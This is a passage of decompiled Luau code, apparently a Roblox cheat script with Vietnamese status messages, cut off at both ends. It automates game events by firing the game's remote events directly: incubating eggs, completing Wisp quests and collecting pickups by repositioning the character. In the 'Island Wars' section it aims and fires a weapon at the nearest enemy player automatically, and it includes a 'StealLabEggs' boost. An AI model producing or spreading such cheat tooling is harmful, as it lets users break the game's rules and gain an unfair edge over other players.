	return tbl4.Rate(tostring(arg2.AssetCategory), tonumber(arg2.AssetScale) or 1, arg2.Mutations)
end

tbl17.Sakura.Pick = function()
	local v, v2, v3 = pairs(tbl5.Get().EggInventory or {})
	local n = -1
	local v4 = nil

	for k, v7 in v, v2, v3 do
		local v8 = tbl17.Sakura.Value(k, v7)

		if v8 then
			local v9 = n

			local v13 = v4
			local v14 = v8
			local v15 = v9

			if v14 > v15 then
				n = v14
				v4 = k
			else
				local v20 = v13
				n = v15
				v4 = v20
			end
		end
	end

	return v4
end

tbl17.Sakura.Need = function()
	local Sakura = tbl4.Require("Data.Sakura")

	if not Sakura then
		return math.huge, math.huge
	end

	local ok, result = pcall(Sakura.GetRequiredCrystals)
	local n

	if ok then
		n = tonumber(result) or 1000
	else
		n = 1000
	end

	local ok2, result2 = pcall(Sakura.GetFreeChargeCap, n)
	local v

	if ok2 then
		v = n
		n = tonumber(result2) or v
	else
		v = n
	end

	if not tbl.IncubatorFullCharge then
		n = v
	end

	return v, n
end

tbl17.Sakura.Incubate = function()
	local sakura = tbl17.Sakura
	local world = Workspace:FindFirstChild("World")
	world = world and world:FindFirstChild("Areas")
	world = world and world:FindFirstChild("CherryBlossom")
	world = world and world:FindFirstChild("IncubatorAnchor")
	world = world and tbl17.Spot(world)

	if world then
		if not tbl17.Prepare() then
			return
		end

		tbl17.Status("AutoIncubator", "Đang tới lò ấp hoa anh đào")

		if not sakura.Reach(world, 4) then
			return
		end

		local sakura2 = tbl5.Get().Sakura

		if type(sakura2) ~= "table" then
			return
		end

		local v, AskLoadEgg, v2, v3, v4, v5, sakura3, v6, v7, min, num, v8, v9, n, n2, v10, sakura4, n3, format, num2, v11, v12, n4, AskMutate, v13, v14, v15, v16, v17, v18, v19, v20, v21

		if sakura2.Egg == false then
			v = sakura.Pick()

			if v then
				sakura.Loaded = v
				AskLoadEgg, v2, v3 = tbl3.Invoke("RF/Bloomery/AskLoadEgg", 5, v)

				if AskLoadEgg then
					v4 = v3
					v5 = v2

					if v5 then
						task.wait(0.5)
						sakura3 = tbl5.Get().Sakura

						if sakura3 then
							sakura2 = sakura3
							v6, v7 = sakura.Need()
							min = math.min
							num = tonumber(tbl5.Get().SakuraCrystals)

							if num then
								v8 = v7
								v9 = min
								n = num
							else
								v8 = v7
								v9 = min
								n = 0
							end

							n2 = tonumber(sakura2.Deposited) or 0
							v10 = v9(n, v8 - n2)

							if v10 > 0 then
								tbl3.Invoke("RF/Bloomery/AskHandoff", 5, math.floor(v10))
								task.wait(0.5)
								sakura4 = tbl5.Get().Sakura
								sakura2 = sakura4 or sakura2
							end

							n3 = tonumber(sakura2.Deposited) or 0

							if n3 < v8 then
								format = string.format
								num2 = tonumber(sakura2.Deposited)

								if num2 then
									v11 = v8
									v12 = format
									n4 = num2
								else
									v11 = v8
									v12 = format
									n4 = 0
								end

								sakura.Note = v12("Đang nạp: %d / %d pha lê", n4, v11)
								return
							end

							AskMutate, v13, v14 = tbl3.Invoke("RF/Bloomery/AskMutate", 5)

							if AskMutate then
								v15 = v13
								v16 = v14

								if v15 then
									sakura.Mutated = sakura.Mutated + 1
									sakura.Loaded = nil
									sakura.Note = "Đã đột biến " .. sakura.Mutated .. " trứng"
									tbl17.Alert("Lò ấp", "Đã đột biến một trứng")
									return
								end
							else
								v15 = v13
								v16 = v14
							end

							v17 = tostring

							if v16 then
								v15 = v16
								v18 = v17
							else
								v18 = v17
							end

							sakura.Note = "Đột biến lỗi: " .. v18(v15)
							return
						end

						v6, v7 = sakura.Need()
						min = math.min
						num = tonumber(tbl5.Get().SakuraCrystals)

						if num then
							v8 = v7
							v9 = min
							n = num
						else
							v8 = v7
							v9 = min
							n = 0
						end

						n2 = tonumber(sakura2.Deposited) or 0
						v10 = v9(n, v8 - n2)

						if v10 > 0 then
							tbl3.Invoke("RF/Bloomery/AskHandoff", 5, math.floor(v10))
							task.wait(0.5)
							sakura4 = tbl5.Get().Sakura
							sakura2 = sakura4 or sakura2
						end

						n3 = tonumber(sakura2.Deposited) or 0

						if n3 < v8 then
							format = string.format
							num2 = tonumber(sakura2.Deposited)

							if num2 then
								v11 = v8
								v12 = format
								n4 = num2
							else
								v11 = v8
								v12 = format
								n4 = 0
							end

							sakura.Note = v12("Đang nạp: %d / %d pha lê", n4, v11)
							return
						end

						AskMutate, v13, v14 = tbl3.Invoke("RF/Bloomery/AskMutate", 5)

						if AskMutate then
							v15 = v13
							v16 = v14

							if v15 then
								sakura.Mutated = sakura.Mutated + 1
								sakura.Loaded = nil
								sakura.Note = "Đã đột biến " .. sakura.Mutated .. " trứng"
								tbl17.Alert("Lò ấp", "Đã đột biến một trứng")
								return
							end
						else
							v15 = v13
							v16 = v14
						end

						v17 = tostring

						if v16 then
							v15 = v16
							v18 = v17
						else
							v18 = v17
						end

						sakura.Note = "Đột biến lỗi: " .. v18(v15)
						return
					end

					v19 = v5
				else
					v19 = v2
					v4 = v3
				end

				v20 = tostring

				if v4 then
					v19 = v4
					v21 = v20
				else
					v21 = v20
				end

				sakura.Note = "Không nạp được trứng: " .. v21(v19)
				return
			end

			sakura.Note = "Không có trứng rảnh để đột biến"
			return
		end

		if sakura2.Egg == nil then
			v = sakura.Pick()

			if v then
				sakura.Loaded = v
				AskLoadEgg, v2, v3 = tbl3.Invoke("RF/Bloomery/AskLoadEgg", 5, v)

				if AskLoadEgg then
					v4 = v3
					v5 = v2

					if v5 then
						task.wait(0.5)
						sakura3 = tbl5.Get().Sakura

						if sakura3 then
							sakura2 = sakura3
							v6, v7 = sakura.Need()
							min = math.min
							num = tonumber(tbl5.Get().SakuraCrystals)

							if num then
								v8 = v7
								v9 = min
								n = num
							else
								v8 = v7
								v9 = min
								n = 0
							end

							n2 = tonumber(sakura2.Deposited) or 0
							v10 = v9(n, v8 - n2)

							if v10 > 0 then
								tbl3.Invoke("RF/Bloomery/AskHandoff", 5, math.floor(v10))
								task.wait(0.5)
								sakura4 = tbl5.Get().Sakura
								sakura2 = sakura4 or sakura2
							end

							n3 = tonumber(sakura2.Deposited) or 0

							if n3 < v8 then
								format = string.format
								num2 = tonumber(sakura2.Deposited)

								if num2 then
									v11 = v8
									v12 = format
									n4 = num2
								else
									v11 = v8
									v12 = format
									n4 = 0
								end

								sakura.Note = v12("Đang nạp: %d / %d pha lê", n4, v11)
								return
							end

							AskMutate, v13, v14 = tbl3.Invoke("RF/Bloomery/AskMutate", 5)

							if AskMutate then
								v15 = v13
								v16 = v14

								if v15 then
									sakura.Mutated = sakura.Mutated + 1
									sakura.Loaded = nil
									sakura.Note = "Đã đột biến " .. sakura.Mutated .. " trứng"
									tbl17.Alert("Lò ấp", "Đã đột biến một trứng")
									return
								end
							else
								v15 = v13
								v16 = v14
							end

							v17 = tostring

							if v16 then
								v15 = v16
								v18 = v17
							else
								v18 = v17
							end

							sakura.Note = "Đột biến lỗi: " .. v18(v15)
							return
						end

						v6, v7 = sakura.Need()
						min = math.min
						num = tonumber(tbl5.Get().SakuraCrystals)

						if num then
							v8 = v7
							v9 = min
							n = num
						else
							v8 = v7
							v9 = min
							n = 0
						end

						n2 = tonumber(sakura2.Deposited) or 0
						v10 = v9(n, v8 - n2)

						if v10 > 0 then
							tbl3.Invoke("RF/Bloomery/AskHandoff", 5, math.floor(v10))
							task.wait(0.5)
							sakura4 = tbl5.Get().Sakura
							sakura2 = sakura4 or sakura2
						end

						n3 = tonumber(sakura2.Deposited) or 0

						if n3 < v8 then
							format = string.format
							num2 = tonumber(sakura2.Deposited)

							if num2 then
								v11 = v8
								v12 = format
								n4 = num2
							else
								v11 = v8
								v12 = format
								n4 = 0
							end

							sakura.Note = v12("Đang nạp: %d / %d pha lê", n4, v11)
							return
						end

						AskMutate, v13, v14 = tbl3.Invoke("RF/Bloomery/AskMutate", 5)

						if AskMutate then
							v15 = v13
							v16 = v14

							if v15 then
								sakura.Mutated = sakura.Mutated + 1
								sakura.Loaded = nil
								sakura.Note = "Đã đột biến " .. sakura.Mutated .. " trứng"
								tbl17.Alert("Lò ấp", "Đã đột biến một trứng")
								return
							end
						else
							v15 = v13
							v16 = v14
						end

						v17 = tostring

						if v16 then
							v15 = v16
							v18 = v17
						else
							v18 = v17
						end

						sakura.Note = "Đột biến lỗi: " .. v18(v15)
						return
					end

					v19 = v5
				else
					v19 = v2
					v4 = v3
				end

				v20 = tostring

				if v4 then
					v19 = v4
					v21 = v20
				else
					v21 = v20
				end

				sakura.Note = "Không nạp được trứng: " .. v21(v19)
				return
			end

			sakura.Note = "Không có trứng rảnh để đột biến"
			return
		end

		v6, v7 = sakura.Need()
		min = math.min
		num = tonumber(tbl5.Get().SakuraCrystals)

		if num then
			v8 = v7
			v9 = min
			n = num
		else
			v8 = v7
			v9 = min
			n = 0
		end

		v10 = v9(n, v8 - (tonumber(sakura2.Deposited) or 0))

		if v10 > 0 then
			tbl3.Invoke("RF/Bloomery/AskHandoff", 5, math.floor(v10))
			task.wait(0.5)
			sakura2 = tbl5.Get().Sakura or sakura2
		end

		if (tonumber(sakura2.Deposited) or 0) < v8 then
			format = string.format
			num2 = tonumber(sakura2.Deposited)

			if num2 then
				v11 = v8
				v12 = format
				n4 = num2
			else
				v11 = v8
				v12 = format
				n4 = 0
			end

			sakura.Note = v12("Đang nạp: %d / %d pha lê", n4, v11)
			return
		end

		AskMutate, v13, v14 = tbl3.Invoke("RF/Bloomery/AskMutate", 5)

		if AskMutate then
			v15 = v13
			v16 = v14

			if v15 then
				sakura.Mutated = sakura.Mutated + 1
				sakura.Loaded = nil
				sakura.Note = "Đã đột biến " .. sakura.Mutated .. " trứng"
				tbl17.Alert("Lò ấp", "Đã đột biến một trứng")
				return
			end
		else
			v15 = v13
			v16 = v14
		end

		v17 = tostring

		if v16 then
			v15 = v16
			v18 = v17
		else
			v18 = v17
		end

		sakura.Note = "Đột biến lỗi: " .. v18(v15)
		return
	end
end

tbl17.Sakura.Refresh = function()
	local sakura = tbl17.Sakura
	local v = tbl5.Get()
	local sakura2

	if type(v.Sakura) == "table" then
		sakura2 = v.Sakura or {}
	else
		sakura2 = {}
	end

	local attribute = Workspace:GetAttribute("GreatBloomEndsAt")
	local v2, v3 = sakura.Need()
	local num = tonumber(v.SakuraCrystals)
	local v4, v5, v6, n

	if num then
		v4 = attribute
		v5 = v2
		v6 = v3
		n = num
	else
		v4 = attribute
		v5 = v2
		v6 = v3
		n = 0
	end

	sakura.Enabled = tbl4.Flag("GameFlags", "GreatBloomEnabled", false) == true
	local enabled = sakura.Enabled
	local live

	if enabled then
		if type(v4) == "number" then
			live = v4 > Workspace:GetServerTimeNow() or #CollectionService:GetTagged("SakuraBloomTree") > 0
		else
			live = #CollectionService:GetTagged("SakuraBloomTree") > 0
		end
	else
		live = enabled
	end

	sakura.Live = live
	local v7, v8, v9

	if type(v4) == "number" then
		if v4 then
			local v10 = v6
			v7 = v4
			local v11 = v5
			v8 = v10
			v9 = v11
		else
			v9 = v5
			v8 = v6
			v7 = nil
		end
	else
		v9 = v5
		v8 = v6
		v7 = nil
	end

	sakura.Ends = v7

	if type(sakura2.Egg) == "string" then
		sakura.Loaded = sakura2.Egg
	end

	local flag

	if sakura2.Egg == false then
		flag = sakura.Pick() ~= nil
	else
		flag = sakura2.Egg ~= nil or sakura.Pick() ~= nil
	end

	local flag2 = sakura2.Unlocked == true
	local v10, v11

	if flag2 then
		if flag then
			local flag3 = n + (tonumber(sakura2.Deposited) or 0) >= math.min(v8, v9)
			v10 = v8
			v11 = flag3
		else
			v10 = v8
			v11 = flag
		end
	else
		v10 = v8
		v11 = flag2
	end

	sakura.WantIncubator = v11
	local str = "Pha lê " .. tbl4.Format(n)
	local str2

	if sakura2.Egg == false then
		str2 = str
	else
		local v12 = str

		if sakura2.Egg == nil then
			str2 = v12
		else
			str2 = v12 .. string.format(" • lò ấp %d / %d", tonumber(sakura2.Deposited) or 0, v10)
		end
	end

	if sakura.Note then
		str2 ..= "\n" .. sakura.Note
	end

	if sakura.Enabled then
		local text = tbl17.Text
		local str3

		if sakura.Live then
			str3 = "\nGreat Bloom đang diễn ra"
		else
			str3 = "\nChưa tới Great Bloom"
		end

		text.Sakura = str2 .. str3
		return
	end

	tbl17.Text.Sakura = str2 .. "\nGreat Bloom đang bị game tắt"
end

tbl17.Chore("Sakura tracker", 5, function()
	return true
end, tbl17.Sakura.Refresh)

tbl17.Add("Great Bloom", 58, "AutoGreatBloom", function()
	return tbl17.Want("AutoGreatBloom") and tbl17.Sakura.Live == true and tbl6.Alive()
end, tbl17.Sakura.Run)

tbl17.Add("Lò ấp", 57, "AutoIncubator", function()
	return tbl.AutoIncubator == true
		and tbl17.Sakura.WantIncubator == true
		and tbl6.Alive()
		and tbl2.Every("IncubatorTry", 20)
end, tbl17.Sakura.Incubate)

tbl17.WispWants = function(arg)
	local hunting = tbl.AutoWisp and tbl17.Wisp.Hunting

	if not hunting then
		return false
	end

	if type(hunting.Match) ~= "table" then
		return false
	end

	if hunting.Match.AreaId then
		return arg.AreaId == hunting.Match.AreaId
	end

	if not hunting.Match.Rarity then
		return false
	end

	local rarity = hunting.Match.Rarity
	return tbl4.RarityOf(tostring(arg.AssetCategory)) == rarity
end

table.insert(tbl10.Boosts, function(arg)
	return tbl.StealLabEggs == true and tbl17.Lab.Missing[arg.Category] == true
end)

table.insert(tbl10.Boosts, function(arg)
	return type(arg.Record) == "table" and tbl17.WispWants(arg.Record)
end)

tbl17.Wisp.Zone = function()
	local world = Workspace:FindFirstChild("World")
	world = world and world:FindFirstChild("Build")
	return world and world:FindFirstChild("EnchantedForestZone")
end

tbl17.Wisp.Refresh = function()
	local wisp = tbl17.Wisp
	local v = tbl5.Get()
	local wispCompanion = v.WispCompanion
	local WispQuests = tbl4.Require("Data.WispQuests")
	wisp.Hunting = nil
	wisp.Task = nil

	if type(wispCompanion) == "table" then
		if type(WispQuests) == "table" then
			if wispCompanion.Unlocked then
				tbl17.Text.Wisp = "Cây phép đã mở"
				return
			end

			if wispCompanion.Accepted then
				local v2 = wispCompanion
				local v3 = WispQuests
				local hunting = type(v3.List) == "table" and v3.List[v2.Stage]

				if hunting then
					local n

					if type(v2.Progress) == "table" then
						n = tonumber(v2.Progress[hunting.Id]) or 0
					else
						n = 0
					end

					if n >= (tonumber(hunting.Target) or math.huge) then
						local v4 = hunting

						if tbl.AutoWisp then
							tbl3.Invoke("RF/WispCompanion/Request", 5, "Claim", v4.Id)
						end

						tbl17.Text.Wisp = "Đã nhận: " .. tostring(v4.Title)
						return
					end

					local v4 = tostring
					local target = hunting.Target
					tbl17.Text.Wisp = string.format(
						"Bước %s: %s (%d / %s)",
						tostring(v2.Stage),
						tostring(hunting.Title),
						n,
						v4(target)
					)

					if hunting.Event == "EggSecured" then
						wisp.Hunting = hunting
						local text = tbl17.Text
						text.Wisp = text.Wisp .. "\nTrộm trứng hợp nhiệm vụ sẽ được tính"
					elseif hunting.Event == "PetFused" then
						local text = tbl17.Text
						text.Wisp = text.Wisp .. "\nCần ghép một thú Enchanted Forest"
					end

					return
				end

				wisp.Task = "Return"
				tbl17.Text.Wisp = "Xong nhiệm vụ, đưa Wisp về cây"
				return
			end

			local v2 = WispQuests
			local n = tonumber(v.SpeedPower) or 0
			local n2 = tonumber(v2.RequiredSpeedPower) or 0
			if n < n2 then
				tbl17.Text.Wisp = "Cần "
					.. tbl4.Format(n2)
					.. " sức mạnh tốc độ, bạn có "
					.. tbl4.Format(n)
				return
			end
			wisp.Task = "Accept"
			tbl17.Text.Wisp = "Sẵn sàng nhận nhiệm vụ Wisp"
			return
		end

		tbl17.Text.Wisp = "Chưa đọc được nhiệm vụ Wisp"
		return
	end

	tbl17.Text.Wisp = "Chưa đọc được nhiệm vụ Wisp"
end

tbl17.Wisp.Visit = function(arg)
	local v = arg and tbl17.Spot(arg)

	if not v then
		return false
	end

	if not tbl17.Prepare() then
		return false
	end

	if tbl7.GoTo(v + Vector3.new(0, 3, 3), nil, { Slack = 3, Budget = 60 }) ~= "arrived" then
		return false
	end

	tbl7.HoldAt(CFrame.new(v + Vector3.new(0, 3, 3)), 0.6)
	return true
end

tbl17.Wisp.Run = function()
	local wisp = tbl17.Wisp
	local v = wisp.Zone()

	if wisp.Task == "Accept" then
		local v2 = wisp
		local v3 = v
		local v4 = v2
		tbl17.Status("AutoWisp", "Đang tới gặp Wisp")
		local visit = v4.Visit
		local v5, v6, wispSpawn

		if v3 then
			local v7 = visit
			local v8 = v3
			local v9 = v4
			v5 = v7
			v6 = v9
			wispSpawn = v8:FindFirstChild("WispSpawn")
		else
			local v7 = visit
			wispSpawn = v3
			local v8 = v4
			v5 = v7
			v6 = v8
		end

		if v5(wispSpawn) then
			tbl3.Invoke("RF/WispCompanion/Request", 5, "Open")
			local Request, v7, v8 = tbl3.Invoke("RF/WispCompanion/Request", 5, "Accept")
			v6.Task = nil
			local v9, v10

			if Request then
				v9 = v7
				v10 = v8

				if v9 ~= false then
					tbl17.Status("AutoWisp", "Đã nhận nhiệm vụ Wisp")
					tbl17.Pause(10)
					return
				end
			else
				v9 = v7
				v10 = v8
			end

			local status = tbl17.Status
			local v11 = tostring
			local v12 = v10
			local v13, v14, v15

			if v12 then
				v13 = status
				v14 = v11
				v15 = v12
			else
				local v16 = v9
				v13 = status
				v14 = v11
				v15 = v16
			end

			v13("AutoWisp", "Nhận nhiệm vụ lỗi: " .. v14(v15))
			tbl17.Pause(60, "Wisp: nhận nhiệm vụ lỗi")
			return
		end

		tbl17.Status("AutoWisp", "Không tới được chỗ Wisp, thử lại sau")
		tbl17.Pause(60, "Wisp: không tới được chỗ nhận")
		return
	end

	local v2 = wisp
	local zone13Props = v
	local v3 = v2

	if v3.Task == "Return" then
		zone13Props = zone13Props and zone13Props:FindFirstChild("Zone13Props")
		tbl17.Status("AutoWisp", "Đang đưa Wisp về cây")
		local visit = v3.Visit
		local v4, v5, wispAnchor

		if zone13Props then
			local v6 = visit
			local v7 = zone13Props
			local v8 = v3
			v4 = v6
			v5 = v8
			wispAnchor = v7:FindFirstChild("WispAnchor")
		else
			local v6 = visit
			wispAnchor = zone13Props
			local v7 = v3
			v4 = v6
			v5 = v7
		end

		if v4(wispAnchor) then
			local Request, v6, v7 = tbl3.Invoke("RF/WispCompanion/Request", 5, "Return")
			v5.Task = nil
			local v8, v9

			if Request then
				v8 = v6
				v9 = v7

				if v8 then
					tbl17.Status("AutoWisp", "Đã phá phong ấn, Cây phép đã mở")
					tbl17.Alert("Wisp", "Cây phép đã mở")
					return
				end
			else
				v8 = v6
				v9 = v7
			end

			local status = tbl17.Status
			local v10 = tostring
			local v11 = v9
			local v12, v13, v14

			if v11 then
				v12 = status
				v13 = v10
				v14 = v11
			else
				local v15 = v8
				v12 = status
				v13 = v10
				v14 = v15
			end

			v12("AutoWisp", "Trả Wisp lỗi: " .. v13(v14))
			tbl17.Pause(60, "Wisp: trả Wisp lỗi")
			return
		end

		tbl17.Status("AutoWisp", "Không tới được cây, thử lại sau")
		tbl17.Pause(60, "Wisp: không tới được cây")
		return
	end
end

tbl17.Chore("Wisp tracker", 5, function()
	return true
end, tbl17.Wisp.Refresh)

tbl17.Add("Wisp", 54, "AutoWisp", function()
	return tbl.AutoWisp == true and tbl17.Wisp.Task ~= nil and tbl6.Alive() and not tbl11.Carrying
end, tbl17.Wisp.Run)

tbl3.On("RE/IslandWars/State", function(snapshot)
	if type(snapshot) == "table" then
		tbl17.Wars.Snapshot = snapshot
		return
	end
end)

tbl17.Wars.Me = function(arg)
	local v = pairs
	local entries

	if type(arg) == "table" then
		entries = arg.Entries or {}
	else
		entries = {}
	end

	for _, entry in v(entries) do
		if type(entry) == "table" and entry.UserId == Players.LocalPlayer.UserId then
			return entry
		end
	end

	return nil
end

tbl17.Wars.InMatch = function()
	if Workspace:GetAttribute("Event_CursedIslandWars") ~= true then
		return false
	end

	local snapshot = tbl17.Wars.Snapshot

	if type(snapshot) ~= "table" then
		return false
	end

	if snapshot.Phase ~= "Prep" and snapshot.Phase ~= "Match" and snapshot.Phase ~= "SuddenDeath" then
		return false
	end

	return tbl17.Wars.Me(snapshot) ~= nil
end

tbl17.Wars.Score = function(arg, arg2, arg3, arg4)
	if type(arg) ~= "table" then
		return nil
	end

	if arg.Team == arg2.Team then
		return nil
	end

	if arg.State ~= "Alive" then
		return nil
	end

	if (tonumber(arg.ShieldUntil) or 0) > arg4 then
		return nil
	end
	local model = arg.Model
	local humanoidRootPart = typeof(model) == "Instance" and model:FindFirstChild("HumanoidRootPart")

	if not humanoidRootPart then
		return nil
	end

	local magnitude = (humanoidRootPart.Position - arg3.Position).Magnitude
	if magnitude > 480 then
		return nil
	end
	return magnitude + (tonumber(arg.Health) or 100), humanoidRootPart
end

tbl17.Wars.Target = function(arg, arg2, arg3)
	local serverTimeNow = Workspace:GetServerTimeNow()
	local v, v2, v3 = pairs(arg.Entries or {})
	local huge = math.huge
	local v4 = nil

	for _, v7 in v, v2, v3 do
		local v8 = serverTimeNow
		local v9 = huge
		local v10 = v4
		local v11 = v8
		local v12, v13 = tbl17.Wars.Score(v7, arg2, arg3, v11)

		if v12 then
			local v14 = v10
			local v15 = v9

			serverTimeNow = v11
			local v19 = v13
			v4 = v14
			local v20 = v12
			local v21 = v15

			if v20 < v21 then
				local v26 = v19
				huge = v20
				v4 = v26
			else
				huge = v21
			end
		else
			local v14 = v9
			local v15 = v10
			serverTimeNow = v11
			huge = v14
			v4 = v15
		end
	end

	return v4
end

tbl17.Wars.Shoot = function()
	local wars = tbl17.Wars
	local snapshot = wars.Snapshot
	local v = wars.Me(snapshot)
	local v2 = tbl6.Root()
	local status = tbl17.Status
	local format = string.format
	local v3 = tostring
	local state

	if v then
		state = v.State or "-"
	else
		state = "-"
	end

	local v4 = v3(state)
	local v5 = tostring
	local health

	if v then
		health = v.Health or "-"
	else
		health = "-"
	end

	local v6 = v5(health)
	local v7 = tostring
	local score

	if v then
		score = v.Score or 0
	else
		score = 0
	end

	status("AutoWarsShoot", format("Island Wars • %s • máu %s • điểm %s", v4, v6, v7(score)))

	if v then
		if v.State ~= "Alive" then
			return
		end

		if not v2 then
			return
		end

		if snapshot.Phase ~= "Match" and snapshot.Phase ~= "SuddenDeath" then
			return
		end

		if os.clock() - (wars.FiredAt or 0) < wars.Cooldown + 0.05 then
			return
		end
		local v8 = wars.Target(snapshot, v, v2)

		local v9 = v8 and tbl17.Tool(function(arg)
			return arg.Name == "PumpkinLauncher"
		end)

		if not v9 then
			return
		end

		if v9.Parent == tbl6.Character() then
			local handle = v9:FindFirstChild("Handle")
			handle = handle and handle:FindFirstChild("Muzzle")

			if not handle then
				return
			end

			local worldPosition = handle.WorldPosition
			wars.FiredAt = os.clock()
			wars.Shot = wars.Shot + 1
			tbl3.Fire("RE/IslandWars/Use", "Launch", wars.Shot, worldPosition, (v8.Position - worldPosition).Unit)
			return
		end

		local v10 = v9

		if not tbl.WarsEquip then
			return
		end

		tbl17.Equip(v10)
		local cooldown = wars.Cooldown
		wars.FiredAt = os.clock() - cooldown + 0.3
		return
	end
end

tbl17.Wars.Run = function()
	local now = os.clock()

	while tbl17.Want("AutoWarsShoot") do
		if tbl17.Wars.InMatch() and os.clock() - now < 55 then
			tbl17.Wars.Shoot()
			task.wait(0.1)
			continue
		end

		break
	end
end

tbl17.Add("Island Wars", 100, "AutoWarsShoot", function()
	return tbl17.Want("AutoWarsShoot") and tbl17.Wars.InMatch()
end, tbl17.Wars.Run)

tbl17.Sweep.Nearest = function(arg, arg2)
	local skip = tbl17.Sweep.Skip
	local v, v2, v3 = ipairs(arg:GetChildren())
	local huge = math.huge
	local v4 = nil

	for _, v7 in v, v2, v3 do
		local v8 = skip[v7]
		local n3, v9, v10, v11, v12

		if v8 then
			n3 = v8
		else
			n3 = 0
		end

		local flag = n3 < os.clock() and tbl17.Spot(v7)
		flag = flag and (flag - arg2.Position).Magnitude

		if flag and flag < huge then
			huge = flag
			v4 = v7
		end
	end

	return v4
end

tbl17.Sweep.Run = function(arg, arg2, arg3, arg4)
	local now = os.clock()
	local n = 0
	local v

	while true do
		if not arg then
			v = n
			break
		end

		if arg.Parent then
			if tbl17.Want(arg2) then
				if tbl6.Alive() then
					if os.clock() - now < 45 then
						local v2 = tbl6.Root()
						v2 = v2 and tbl17.Sweep.Nearest(arg, v2)

						if v2 then
							local v3 = tbl17.Spot(v2)
							tbl17.Status(arg2, "Đang nhặt " .. arg3 .. " • " .. n)

							if v3 and tbl17.Reach3D(v3, 20) then
								tbl7.HoldAt(CFrame.new(v3), 0.15)

								if arg4 then
									arg4(v2)
								end

								n += 1
							end

							tbl17.Sweep.Skip[v2] = os.clock() + 3
							continue
						end

						tbl17.Status(arg2, "Chờ " .. arg3 .. " xuất hiện")
						task.wait(0.5)
						return n
					end

					v = n
					break
				end

				v = n
				break
			end

			v = n
			break
		end

		v = n
		break
	end

	return v
end

tbl17.LightDark = function()
	local localPlayer = Players.LocalPlayer

	if tbl17.Prepare() then
		if type(localPlayer:GetAttribute("LvdTeam")) ~= "string" and tbl2.Every("LvdTeam", 15) then
			tbl17.Status("AutoLightDark", "Đang chọn phe")
			tbl3.Fire("RE/LightVsDarkness/AskSelectTeam", "Random")
			task.wait(2)
		end

		local FetchPowerUps, v, tbl26 = tbl3.Invoke("RF/LightVsDarkness/FetchPowerUps", 4)
		local serverTimeNow = Workspace:GetServerTimeNow()
		local v2 = pairs
		local v3, v4

		if FetchPowerUps then
			v3 = v
			v4 = v2

			if type(tbl26) == "table" then
				tbl26 = tbl26 or {}
			else
				tbl26 = {}
			end
		else
			v3 = v
			v4 = v2
			tbl26 = {}
		end

		local v5, v6, v7 = v4(tbl26)
		local n = 0

		for k, v10 in v5, v6, v7 do
			local flag = type(v10) == "table"
			local num, v11, v12, v13, v14

			if flag then
				num = tonumber(v10.X)
			else
				num = flag
			end

			if num then
				local vector = Vector3.new
				local x = v10.X
				local num2 = tonumber(v10.Y)
				local v19, v20, n4, v21, v22, v23, v24

				if num2 then
					v19 = vector
					v20 = x
					n4 = num2
				else
					v19 = vector
					v20 = x

					n4 = 0
				end

				local num3 = tonumber(v10.Z)
				local n5, v25, v26, v27, v28

				if num3 then
					n5 = num3
				else
					n5 = 0
				end

				num = v19(v20, n4, n5)
			end

			if num then
				local num2 = tonumber(v10.LandAt)
				local n4, v15, v16, v17, v18

				if num2 then
					n4 = num2
				else
					n4 = 0
				end

				if n4 <= serverTimeNow and tbl17.Want("AutoLightDark") then
					tbl17.Status("AutoLightDark", "Đang nhặt vật phẩm")

					if tbl17.Reach3D(num + Vector3.new(0, 2, 0), 15) then
						local fire = tbl3.Fire
						local id = v10.Id
						local v23, v24, v25, v26, v27, v28, v29, v30

						if id then
							local v31 = v3

							v23 = num
							v24 = v31
							v25 = fire
							v26 = id
						else
							local v31 = v3

							v23 = num
							v24 = v31
							v25 = fire
							v26 = k
						end

						v25("RE/LightVsDarkness/AskCollectPowerUp", v24, v26)
						tbl7.HoldAt(CFrame.new(v23 + Vector3.new(0, 2, 0)), 0.2)
						v3 = v24

						n += 1
					end
				end
			end
		end

		if
			n + tbl17.Sweep.Run(Workspace:FindFirstChild("LightVsDarknessRings"), "AutoLightDark", "vòng sáng") == 0
		then
			tbl17.Pause(5, "Ánh sáng vs Bóng tối: chờ vật phẩm")
		end

		return
	end
end

tbl17.Add("Ánh sáng vs Bóng tối", 74, "AutoLightDark", function()
	return tbl17.Want("AutoLightDark") and tbl17.Admin("LightVsDarkness") and tbl6.Alive() and not tbl11.Carrying
end, tbl17.LightDark, true)

tbl17.Sammy = function()
	if tbl17.Prepare() then
		if tbl17.Sweep.Run(Workspace:FindFirstChild("SammyEmpPickups"), "AutoSammy", "pin Sammy") > 0 then
			return
		end
		tbl17.Pause(5, "Sammy: chờ pin xuất hiện")
		return
	end
end

tbl17.Add("Sammy", 72, "AutoSammy", function()
	return tbl17.Want("AutoSammy")
		and tbl17.Admin("SammyEvent")
		and Workspace:FindFirstChild("SammyEmpPickups") ~= nil
		and tbl6.Alive()
		and not tbl11.Carrying
end, tbl17.Sammy, true)

tbl17.Beanstalk = function()
	local localPlayer = Players.LocalPlayer
	local num = tonumber(localPlayer:GetAttribute("BeanstalkStage"))
	local beanstalkEventMap = Workspace:FindFirstChild("BeanstalkEventMap")
	local sections, v

	if beanstalkEventMap then
		local v2 = num
		sections = beanstalkEventMap:FindFirstChild("Sections")
		v = v2
	else
		local v2 = num
		sections = beanstalkEventMap
		v = v2
	end

	if v then
		if not tbl17.Prepare() then
			return
		end

		if v == 1 then
			if
				tbl17.Sweep.Run(
					Workspace:FindFirstChild("BeanstalkFireflies", true),
					"AutoBeanstalk",
					"đom đóm",
					function()
						tbl3.Fire("RE/BeanstalkEvent/AskCatchFirefly")
					end
				) == 0
			then
				tbl17.Pause(5, "Cây đậu thần: chờ đom đóm")
			end

			return
		end

		if v == 2 then
			local stage2 = sections
			stage2 = stage2 and stage2:FindFirstChild("Stage2")
			stage2 = stage2 and stage2:FindFirstChild("PourZone")
			stage2 = stage2 and tbl17.Spot(stage2)

			if stage2 then
				tbl17.Status("AutoBeanstalk", "Đang tưới cây đậu")

				if tbl17.Reach3D(stage2 + Vector3.new(0, 3, 0), 30) then
					local n = 10
					local n2 = 1
					local n3 = 0 + n2
					tbl3.Fire("RE/BeanstalkEvent/AskPour")
					tbl7.HoldAt(CFrame.new(stage2 + Vector3.new(0, 3, 0)), 0.5)
					local n4 = n3 + n2

					while true do
						tbl3.Fire("RE/BeanstalkEvent/AskPour")
						tbl7.HoldAt(CFrame.new(stage2 + Vector3.new(0, 3, 0)), 0.5)

						if n4 + n2 <= n then
							n4 += n2
						else
							break
						end
					end
				end

				return
			end

			tbl17.Pause(10, "Cây đậu thần: chưa thấy chỗ tưới")
